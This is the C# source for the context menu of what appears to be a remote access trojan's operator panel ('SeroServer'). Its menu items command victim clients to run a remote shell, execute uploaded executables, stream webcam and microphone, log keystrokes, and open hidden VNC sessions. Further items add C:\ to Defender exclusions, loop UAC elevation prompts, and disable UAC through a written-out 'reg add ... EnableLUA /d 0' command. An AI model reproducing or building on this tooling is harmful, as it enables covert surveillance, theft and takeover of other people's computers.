using System.Windows;
using System.Windows.Controls;
using SeroServer.Net;
using SeroServer.Protocol;
using ContextMenu = System.Windows.Controls.ContextMenu;
using MenuItem = System.Windows.Controls.MenuItem;
using Separator = System.Windows.Controls.Separator;

namespace SeroServer.UI;

/// <summary>
/// Builds the same context menu used on the Online tab's GridClients,
/// so it can be reused inside feature windows (RDP, Webcam, HVNC).
/// </summary>
internal static class FeatureContextMenu
{
    internal static ContextMenu Build(
        TlsServer server,
        string clientId,
        ServerWindow mainWindow,
        string? excludeWindowType = null)
    {
        var menu = new ContextMenu();

        // ── Administration ──────────────────────────────────────────────
        var admin = MakeParent(Lang.Get("FEAT_GRP_ADMIN"), "SvgImages/Business Objects/BO_Security_Permission.svg");
        admin.Items.Add(MakeItem(Lang.Get("FEAT_REMOTE_SHELL"),    "SvgImages/Icon Builder/Actions_Window.svg", () =>
        {
            var clients = new System.Collections.Generic.List<Data.ConnectedClient>();
            if (server.ConnectedClients.TryGetValue(clientId, out var c)) clients.Add(c);
            mainWindow.OpenFeatureWindow<RemoteShellWindow>(clientId, () => new RemoteShellWindow(server, clients));
        }));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_FILE_MANAGER"),    "SvgImages/Icon Builder/Actions_FolderOpen.svg",   () => mainWindow.OpenFeatureWindow<FileManagerWindow>(clientId, () => new FileManagerWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_PROCESS_MGR"),     "SvgImages/Business Objects/BO_Task.svg",           () => mainWindow.OpenFeatureWindow<ProcessManagerWindow>(clientId, () => new ProcessManagerWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_STARTUP_MGR"),     "SvgImages/Icon Builder/Actions_Clock.svg",        () => mainWindow.OpenFeatureWindow<StartupManagerWindow>(clientId, () => new StartupManagerWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_TCP_CONN"),        "SvgImages/Icon Builder/Actions_List.svg",         () => mainWindow.OpenFeatureWindow<TcpManagerWindow>(clientId, () => new TcpManagerWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_SERVICE_MGR"),     "SvgImages/Business Objects/BO_Appointment.svg",   () => mainWindow.OpenFeatureWindow<ServiceManagerWindow>(clientId, () => new ServiceManagerWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_WINDOW_MGR"),      "SvgImages/Icon Builder/Electronics_DesktopWindows.svg", () => mainWindow.OpenFeatureWindow<WindowManagerWindow>(clientId, () => new WindowManagerWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_REGISTRY_EDITOR"), "SvgImages/Icon Builder/Actions_Database.svg",     () => mainWindow.OpenFeatureWindow<RegistryEditorWindow>(clientId, () => new RegistryEditorWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_INSTALLED_APPS"),  "SvgImages/Business Objects/BO_Product.svg",       () => mainWindow.OpenFeatureWindow<InstalledAppsWindow>(clientId, () => new InstalledAppsWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_DEVICE_MGR"),      "SvgImages/Icon Builder/Electronics_Printer.svg",  () => mainWindow.OpenFeatureWindow<DeviceManagerWindow>(clientId, () => new DeviceManagerWindow(server, clientId, clientId))));
        admin.Items.Add(MakeItem(Lang.Get("FEAT_SOCKS5"),          "SvgImages/Icon Builder/Electronics_Router.svg",   () => mainWindow.OpenFeatureWindow<Socks5Window>(clientId, () => new Socks5Window(server, clientId, clientId))));
        admin.Items.Add(new Separator());
        admin.Items.Add(MakeItem(Lang.Get("FEAT_REMOTE_EXEC"), "SvgImages/Icon Builder/Actions_Send.svg", () =>
        {
            var dlg = new Microsoft.Win32.OpenFileDialog
            {
                Filter = "Executable (*.exe)|*.exe|All Files (*.*)|*.*",
                Title = "Select file to execute on client"
            };
            if (dlg.ShowDialog() == true)
            {
                var data = new RemoteFileExecData
                {
                    FileName = System.IO.Path.GetFileName(dlg.FileName),
                    FileBase64 = Convert.ToBase64String(System.IO.File.ReadAllBytes(dlg.FileName))
                };
                _ = server.SendToClient(clientId, new Packet
                {
                    Type = PacketType.RemoteFileExec,
                    Data = Newtonsoft.Json.JsonConvert.SerializeObject(data)
                });
                ServerWindow.ReportGlobalActivity("Remote execute", clientId, "running");
            }
        }));
        menu.Items.Add(admin);

        // ── Monitoring ──────────────────────────────────────────────────
        var monitoring = MakeParent(Lang.Get("FEAT_GRP_MONITORING"), "SvgImages/Business Objects/BO_Scheduler.svg");
        if (excludeWindowType != "RemoteDesktopWindow")
            monitoring.Items.Add(MakeItem(Lang.Get("FEAT_REMOTE_DESKTOP"), "SvgImages/Icon Builder/Electronics_TV.svg",          () => mainWindow.OpenFeatureWindow<RemoteDesktopWindow>(clientId, () => new RemoteDesktopWindow(server, clientId))));
        if (excludeWindowType != "WebcamWindow")
            monitoring.Items.Add(MakeItem(Lang.Get("FEAT_WEBCAM"),         "SvgImages/Icon Builder/Electronics_Video.svg",        () => mainWindow.OpenFeatureWindow<WebcamWindow>(clientId, () => new WebcamWindow(server, clientId))));
        if (excludeWindowType != "HvncWindow")
            monitoring.Items.Add(MakeItem(Lang.Get("FEAT_HVNC"),           "SvgImages/Icon Builder/Security_VisibilityOff.svg",    () => mainWindow.OpenFeatureWindow<HvncWindow>(clientId, () => new HvncWindow(server, clientId))));
        monitoring.Items.Add(MakeItem(Lang.Get("FEAT_MICROPHONE"),     "SvgImages/Icon Builder/Electronics_Microphone.svg",  () => mainWindow.OpenFeatureWindow<MicrophoneWindow>(clientId, () => new MicrophoneWindow(server, clientId, clientId))));
        monitoring.Items.Add(MakeItem(Lang.Get("FEAT_KEYLOGGER"),      "SvgImages/Icon Builder/Electronics_Keyboard.svg",    () => mainWindow.OpenFeatureWindow<KeyloggerWindow>(clientId, () => new KeyloggerWindow(server, clientId, clientId))));
        monitoring.Items.Add(new Separator());
        monitoring.Items.Add(MakeItem(Lang.Get("FEAT_PERF_MONITOR"),   "SvgImages/Business Objects/BO_Dashboard.svg",        () => mainWindow.OpenFeatureWindow<PerformanceMonitorWindow>(clientId, () => new PerformanceMonitorWindow(server, clientId, clientId))));
        menu.Items.Add(monitoring);

        // ── Miscellaneous ───────────────────────────────────────────────
        var misc = MakeParent(Lang.Get("FEAT_GRP_MISC"), "SvgImages/Icon Builder/Actions_Settings.svg");
        misc.Items.Add(MakeItem(Lang.Get("FEAT_EXCLUDE_DEFENDER"), "SvgImages/Icon Builder/Actions_Filter.svg", () =>
        {
            _ = server.SendToClient(clientId, new Packet { Type = PacketType.DefenderExclude, Data = "{}" });
            ServerWindow.ReportGlobalActivity("Exclude C:\\", clientId, "complete");
            ServerWindow.LogGlobal(string.Format(Lang.Get("EVT_EXCLUDE_DEFENDER"), clientId));
        }));
        misc.Items.Add(MakeItem(Lang.Get("FEAT_DISABLE_UAC"), "SvgImages/Business Objects/BO_Role.svg", () =>
        {
            _ = server.SendToClient(clientId, new Packet
            {
                Type = PacketType.AutoTaskShell,
                Data = Newtonsoft.Json.JsonConvert.SerializeObject(new { Command = "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA /t REG_DWORD /d 0 /f" })
            });
            ServerWindow.ReportGlobalActivity("Disable UAC", clientId, "running");
            ServerWindow.LogGlobal(string.Format(Lang.Get("EVT_DISABLE_UAC"), clientId));
        }));
        menu.Items.Add(misc);

        // ── Fun ─────────────────────────────────────────────────────────
        var fun = MakeParent(Lang.Get("FEAT_GRP_FUN"), "SvgImages/Business Objects/BO_Attention.svg");
        fun.Items.Add(MakeItem(Lang.Get("FEAT_FUN_PANEL"),  "SvgImages/Icon Builder/Actions_Rating.svg",   () => mainWindow.OpenFeatureWindow<FunWindow>(clientId, () => new FunWindow(server, clientId, clientId))));
        fun.Items.Add(new Separator());
        fun.Items.Add(MakeItem(Lang.Get("FEAT_TIKTOK_BOT"), "SvgImages/Business Objects/BO_Note.svg",      () => mainWindow.OpenFeatureWindow<TikTokWindow>(clientId, () => new TikTokWindow(server))));
        menu.Items.Add(fun);

        menu.Items.Add(new Separator());

        // ── Client Management ───────────────────────────────────────────
        var mgmt = MakeParent(Lang.Get("FEAT_GRP_CLIENT"), "SvgImages/Icon Builder/Electronics_LaptopWindows.svg");
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_UAC_ELEVATION"), "SvgImages/Business Objects/BO_User.svg", () =>
        {
            _ = server.SendToClient(clientId, new Packet { Type = PacketType.RequestElevation, Data = "{}" });
            ServerWindow.ReportGlobalActivity("UAC elevation", clientId, "running");
            ServerWindow.LogGlobal(string.Format(Lang.Get("EVT_UAC_ELEVATION"), clientId));
        }));
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_LOOP_UAC"), "SvgImages/Business Objects/BO_Audit_ChangeHistory.svg", () =>
        {
            _ = server.SendToClient(clientId, new Packet { Type = PacketType.RequestElevationLoop, Data = "{}" });
            ServerWindow.ReportGlobalActivity("Loop UAC", clientId, "running");
            ServerWindow.LogGlobal(string.Format(Lang.Get("EVT_LOOP_UAC"), clientId));
        }));
        mgmt.Items.Add(new Separator());
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_UPDATE_CLIENT"), "SvgImages/Icon Builder/Actions_Refresh.svg", () =>
        {
            _ = server.SendToClient(clientId, new Packet { Type = PacketType.UpdateClient, Data = "{}" });
            ServerWindow.ReportGlobalActivity("Update client", clientId, "running");
            ServerWindow.LogGlobal(string.Format(Lang.Get("EVT_UPDATE_CLIENT"), clientId));
        }));
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_DISCONNECT"), "SvgImages/Icon Builder/Actions_Remove.svg", () =>
        {
            _ = server.SendToClient(clientId, new Packet { Type = PacketType.Disconnect, Data = "{}" });
            ServerWindow.ReportGlobalActivity("Disconnect", clientId, "complete");
            ServerWindow.LogGlobal(string.Format(Lang.Get("EVT_DISCONNECT"), clientId));
        }));
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_UNINSTALL"), "SvgImages/Icon Builder/Actions_Trash.svg", () =>
        {
            if (MessageBox.Show(Lang.Get("POPUP_UNINSTALL_CONFIRM"), Lang.Get("POPUP_CONFIRM"), MessageBoxButton.YesNo, MessageBoxImage.Warning) == MessageBoxResult.Yes)
            {
                _ = server.SendToClient(clientId, new Packet { Type = PacketType.Uninstall, Data = "{}" });
                ServerWindow.ReportGlobalActivity("Uninstall", clientId, "complete");
                ServerWindow.LogGlobal(string.Format(Lang.Get("EVT_UNINSTALL"), clientId));
            }
        }));
        mgmt.Items.Add(new Separator());
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_SET_TAG"), "SvgImages/Icon Builder/Actions_Label.svg", () =>
        {
            if (server.ConnectedClients.TryGetValue(clientId, out var c))
            {
                var dlg = new TagDialog(c.Tag);
                if (dlg.ShowDialog() == true)
                {
                    c.Tag = dlg.TagValue;
                    mainWindow.Store.SetTag(c.Hwid, dlg.TagValue);
                }
            }
        }));
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_VIEW_LOGS"), "SvgImages/Business Objects/BO_Report.svg", () =>
        {
            if (server.ConnectedClients.TryGetValue(clientId, out var c)
                && mainWindow.Store.AllClients.TryGetValue(c.Hwid, out var record))
            {
                mainWindow.OpenFeatureWindow<ClientLogWindow>(clientId, () => new ClientLogWindow(record));
            }
        }));
        mgmt.Items.Add(MakeItem(Lang.Get("FEAT_COPY_IP"), "SvgImages/Icon Builder/Actions_Copy.svg", () =>
        {
            if (server.ConnectedClients.TryGetValue(clientId, out var c))
                Clipboard.SetText(c.IP);
        }));
        menu.Items.Add(mgmt);

        return menu;
    }

    private static MenuItem MakeParent(string header, string svgPath)
    {
        var mi = new MenuItem { Header = header };
        mi.Icon = MakeIcon(svgPath);
        return mi;
    }

    private static MenuItem MakeItem(string header, string svgPath, Action onClick)
    {
        var mi = new MenuItem { Header = header };
        mi.Icon = MakeIcon(svgPath);
        mi.Click += (_, _) =>
        {
            try { onClick(); }
            catch (Exception ex) { System.Diagnostics.Debug.WriteLine($"[FeatureMenu] {header}: {ex.Message}"); }
        };
        return mi;
    }

    private static System.Windows.FrameworkElement MakeIcon(string svgPath)
    {
        try
        {
            var xaml = $"<dx:DXImage xmlns:dx=\"http://schemas.devexpress.com/winfx/2008/xaml/core\" " +
                       $"Source=\"{{dx:DXImageExtension '{svgPath}'}}\" Width=\"14\" Height=\"14\"/>";
            return (System.Windows.FrameworkElement)System.Windows.Markup.XamlReader.Parse(xaml);
        }
        catch
        {
            return new System.Windows.Shapes.Rectangle { Width = 14, Height = 14, Fill = System.Windows.Media.Brushes.Transparent };
        }
    }
}
